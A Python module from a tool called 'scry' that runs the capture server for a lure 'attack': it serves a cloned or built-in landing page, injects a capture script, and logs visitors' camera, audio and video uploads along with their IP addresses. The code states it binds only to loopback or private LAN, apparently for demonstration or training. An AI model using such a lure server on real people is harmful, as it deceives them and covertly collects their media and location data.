"""The participant-facing capture server.

One capture server runs per active attack, on that attack's own host/port. It
serves the landing page and the participant-side capture script, and receives
captures. It does not serve the operator dashboard; that is a separate,
loopback-only control server (:mod:`scry.control`).

Binding is loopback or private-LAN only (:mod:`scry.netutil`); there
is no tunnelling. While an attack is paused, the landing page is withheld and
captures are ignored.
"""

from __future__ import annotations

import ipaddress
import json
import secrets
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import TYPE_CHECKING
from urllib.parse import parse_qs, urlsplit

from . import capture as cap
from . import templates

if TYPE_CHECKING:
    from .manager import RunningAttack

WEB_DIR = Path(__file__).parent / "web"
_MAX_BODY = 64 * 1024 * 1024

_MEDIA_KINDS = {cap.KIND_CAMERA, cap.KIND_AUDIO, cap.KIND_VIDEO}
_ASSET_MIME = {
    ".css": "text/css; charset=utf-8", ".js": "application/javascript; charset=utf-8",
    ".png": "image/png", ".jpg": "image/jpeg", ".jpeg": "image/jpeg",
    ".gif": "image/gif", ".svg": "image/svg+xml", ".webp": "image/webp",
    ".ico": "image/x-icon", ".woff": "font/woff", ".woff2": "font/woff2",
    ".ttf": "font/ttf", ".otf": "font/otf", ".eot": "application/vnd.ms-fontobject",
    ".json": "application/json",
}


class _CaptureHandler(BaseHTTPRequestHandler):
    server_version = "scry"
    protocol_version = "HTTP/1.1"

    @property
    def running(self) -> "RunningAttack":
        return self.server.running  # type: ignore[attr-defined]

    def _send(self, code: int, body: bytes, content_type: str = "text/plain; charset=utf-8") -> None:
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _json(self, code: int, obj) -> None:
        self._send(code, json.dumps(obj).encode("utf-8"), "application/json; charset=utf-8")

    def _read_body(self) -> bytes:
        length = int(self.headers.get("Content-Length") or 0)
        if length <= 0 or length > _MAX_BODY:
            return b""
        return self.rfile.read(length)

    def log_message(self, fmt: str, *args) -> None:
        pass

    def do_HEAD(self) -> None:
        self.do_GET()

    def do_GET(self) -> None:
        parts = urlsplit(self.path)
        path = parts.path
        query = parse_qs(parts.query)
        if path in ("/", "/index.html"):
            return self._serve_landing()
        if path == "/scry/client.js":
            return self._serve_client_js(query.get("sid", [""])[0])
        if path == "/scry/lure-asset":
            return self._serve_lure_asset()
        if self._serve_landing_asset(path):
            return
        return self._send(404, b"not found")

    def _serve_landing(self) -> None:
        running = self.running
        if running.paused:
            return self._send(503, b"temporarily unavailable")
        atk = running.attack
        sid = secrets.token_hex(8)
        try:
            raw = templates.load_landing(atk.config.landing, running.workspace_templates,
                                         atk.config.lure)
        except FileNotFoundError as exc:
            return self._send(500, str(exc).encode("utf-8"))
        self._send(200, templates.inject_capture(raw, sid).encode("utf-8"),
                   "text/html; charset=utf-8")

    def _serve_client_js(self, sid: str) -> None:
        if not sid:
            return self._send(400, b"missing sid")
        js = (WEB_DIR / "client.js").read_text(encoding="utf-8")
        cfg = json.dumps(self.running.client_config(sid))
        self._send(200, js.replace("__SCRY_CONFIG__", cfg).encode("utf-8"),
                   "application/javascript; charset=utf-8")

    def _serve_landing_asset(self, path: str) -> bool:
        """Serve a sibling asset file of a clone/builtin landing (css, img, font)."""
        landing = self.running.attack.config.landing
        if landing == "lure":
            return False
        if landing.startswith("clone:"):
            base = templates.clone_dir(self.running.workspace_templates, landing[6:]).resolve()
        else:
            base = (templates.BUILTIN_DIR / landing).resolve()
        rel = path.lstrip("/")
        if not rel or rel in ("index.html",):
            return False
        try:
            target = (base / rel).resolve()
        except (OSError, ValueError):
            return False
        if base not in target.parents or not target.is_file():
            return False
        self._send(200, target.read_bytes(), _ASSET_MIME.get(target.suffix.lower(),
                                                              "application/octet-stream"))
        return True

    def _serve_lure_asset(self) -> None:
        lure = self.running.attack.config.lure
        if lure.kind not in ("local_video", "local_image") or not lure.value:
            return self._send(404, b"no lure asset")
        p = Path(lure.value)
        if not p.is_file():
            return self._send(404, b"lure asset missing")
        mime = "video/mp4" if lure.kind == "local_video" else "image/jpeg"
        self._send(200, p.read_bytes(), mime)

    def do_POST(self) -> None:
        parts = urlsplit(self.path)
        segs = [s for s in parts.path.split("/") if s]
        if len(segs) == 3 and segs[0] == "c":
            return self._handle_capture(segs[1], segs[2], parse_qs(parts.query))
        return self._send(404, b"not found")

    def _handle_capture(self, sid: str, kind: str, query: dict) -> None:
        if kind not in cap.KINDS:
            return self._send(400, b"bad kind")
        if self.running.paused:  # a paused attack records nothing
            return self._json(200, {"ok": True, "paused": True})
        client_ip = self.client_address[0]
        public_ip = self._origin_ip(client_ip)
        body = self._read_body()
        log = self.running.log

        if kind in _MEDIA_KINDS:
            mime = self.headers.get("Content-Type", "application/octet-stream")
            if not body:
                log.record(sid, kind, client_ip=client_ip, public_ip=public_ip,
                           status=cap.STATUS_UNAVAILABLE, data={"reason": "empty media body"})
                return self._json(200, {"ok": True})
            fname = log.save_media(body, mime, sid, kind)
            try:
                index = int(query.get("i", ["0"])[0])
            except ValueError:
                index = 0
            log.record(sid, kind, client_ip=client_ip, public_ip=public_ip, status=cap.STATUS_OK,
                       data={"index": index, "bytes": len(body)},
                       media_file=fname, media_mime=mime)
            return self._json(200, {"ok": True})

        try:
            payload = json.loads(body.decode("utf-8")) if body else {}
        except (ValueError, UnicodeDecodeError):
            payload = {}
        status = str(payload.pop("status", cap.STATUS_OK)) if isinstance(payload, dict) else cap.STATUS_OK
        data = payload if isinstance(payload, dict) else {"value": payload}
        log.record(sid, kind, client_ip=client_ip, public_ip=public_ip, status=status, data=data)
        self._json(200, {"ok": True})

    def _origin_ip(self, client_ip: str) -> str:
        """The target's true origin IP, when the request came through a proxy or tunnel.

        The socket peer (client_ip) is the direct connection. If a reverse proxy or
        tunnel sits in front, it forwards the real client in X-Forwarded-For /
        X-Real-IP; we take the first hop there. On a direct LAN or loopback hit there
        is no such header, so this stays empty and client_ip is the real address.
        Honest by construction: never guessed, only read from a header the proxy set.
        """
        fwd = self.headers.get("X-Forwarded-For") or self.headers.get("X-Real-IP") or ""
        first = fwd.split(",")[0].strip()
        if not first or first == client_ip:
            return ""
        try:
            ipaddress.ip_address(first)
        except ValueError:
            return ""
        return first


def build_capture_server(running: "RunningAttack") -> ThreadingHTTPServer:
    httpd = ThreadingHTTPServer((running.host, running.port), _CaptureHandler)
    httpd.running = running  # type: ignore[attr-defined]
    running.port = httpd.server_address[1]
    return httpd
